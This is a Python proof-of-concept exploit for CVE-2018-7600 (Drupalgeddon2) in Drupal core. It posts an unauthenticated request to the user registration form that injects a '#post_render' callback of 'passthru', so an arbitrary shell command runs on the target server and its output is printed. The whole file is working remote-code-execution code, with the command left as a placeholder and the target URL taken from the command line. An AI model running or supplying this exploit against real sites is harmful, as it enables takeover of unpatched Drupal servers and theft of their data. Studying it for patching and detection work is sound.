#!/usr/bin/env python3
# CVE-2018-7600 - Drupal core SA-CORE-2018-002 (Drupalgeddon2)
# Affected: Drupal 7.x < 7.58, 8.3.x < 8.3.9, 8.4.x < 8.4.6, 8.5.x < 8.5.1
# Unauthenticated: injects '#post_render' into the register form (Form API)
# and reads the command output in-band (no callback).
import sys
import requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://127.0.0.1:8080"
cmd = "seu command aqui"


def exploit(url):
    return requests.post(
        url + "/user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax",
        data={
            "form_id": "user_register_form",
            "_drupal_ajax": "1",
            "mail[#post_render][]": "passthru",
            "mail[#type]": "markup",
            "mail[#markup]": cmd,
        },
        timeout=15,
    )


res = exploit(BASE)
print("\n================ command output ================")
print(res.text.split('[{"command":')[0].strip())
